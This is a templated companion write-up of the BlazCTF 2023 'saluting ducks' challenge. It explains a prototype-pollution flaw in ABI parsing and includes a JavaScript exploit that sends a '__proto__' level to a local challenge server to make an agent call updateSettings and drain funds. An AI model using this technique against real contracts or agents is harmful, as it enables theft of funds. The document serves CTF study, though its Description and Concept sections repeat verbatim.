# saluting ducks

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-90FF79ECD7235412`
> Repository: fuzzland/blazctf-2023
> Original path: solutions/saluting-ducks.md
> Source: https://github.com/fuzzland/blazctf-2023/blob/935b686081e771aaf56e1a09c2b8bc4b425f4696/solutions/saluting-ducks.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Blazctf 2023
**Difficulty:** 

## Description

There is a bug in ABI parsing logic. There is no check of hasOwnProperty when iterating over the properties of the ABI. So, this would also loop over the properties of proto. If we can conduct prototype pollution, we can pollute the ABI (control the function types and signature) and make the contract call an arbitrary function. To pollute proto, you can provide a string in the field action.level. Setting action.level to proto would cause prototype pollution (we can control lastCombined and level). Notice that when action.level is a string, (action.level = duckMaxLevel) would always be false. By bruteforcing the second argument of duckNames in the exploit above, you can make the agent call updateSettings in the contract and drain the fund.

## Concept

There is a bug in ABI parsing logic. There is no check of hasOwnProperty when iterating over the properties of the ABI. So, this would also loop over the properties of proto. If we can conduct prototype pollution, we can pollute the ABI (control the function types and signature) and make the contract call an arbitrary function. To pollute proto, you can provide a string in the field action.level. Setting action.level to proto would cause prototype pollution (we can control lastCombined and level). Notice that when action.level is a string, (action.level = duckMaxLevel) would always be false. By bruteforcing the second argument of duckNames in the exploit above, you can make the agent call updateSettings in the contract and drain the fund.

## Objective

Reproduce the documented solution for saluting ducks and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```javascript
for (let input in functionAbi.inputs) {
    try {
        // get the type of the input, allowing for shorthand
        let ty = functionAbi.inputs[input].type || functionAbi.inputs[input];
        ...
    } catch {}
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```javascript
avoid((action.level = duckMaxLevel), "Invalid level")
state.ducks[action.level].amount += 1;
state.ducks[action.level].names = state.ducks[action.level].names || [];
state.ducks[action.level].names.push((action.duckNames).join("❤️"));
state.ducks[action.level].lastCombined = action.duckNames[0];
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```javascript
const axios = require('axios');
const userToken = web3.utils.randomHex(32);
async function register_duck() {
    const rewardAddr = web3.eth.accounts.create().address;

    let res = await axios.get('http://localhost:8585/register?userToken=' + userToken + '&rewardAddr=' + rewardAddr)
    console.log(res.data)
}
async function checkpoint(seq, _userToken=null) {
    let res = await axios.post('http://localhost:8585/checkpoint', {
        userToken: _userToken || userToken,
        sequences: seq
    })
    console.log(res.data)
}
async function main() {
    await register_duck();
    await checkpoint([
        {
            type: "mint",
            timestamp: new Date().getTime() / 1000 ,
            duckName: "duck1"
        },
        
    ]);

    // sleep 5 seconds
    await new Promise(resolve => setTimeout(resolve, 5000));
    await checkpoint([
        {
            type: "mint",
            timestamp: new Date().getTime() / 1000,
            duckName: "duck1"
        },
        {
            type: "combine",
            timestamp: new Date().getTime() / 1000,
            level: "__proto__",
            duckNames: ["", ""]
        },
    ]);

    await checkpoint([], "lastCombined");
}

main().then(() => console.log("done"))
```

## Source

- Repository: `fuzzland/blazctf-2023`
- Path: `solutions/saluting-ducks.md`
- Commit: `935b686081e771aaf56e1a09c2b8bc4b425f4696`
- URL: https://github.com/fuzzland/blazctf-2023/blob/935b686081e771aaf56e1a09c2b8bc4b425f4696/solutions/saluting-ducks.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
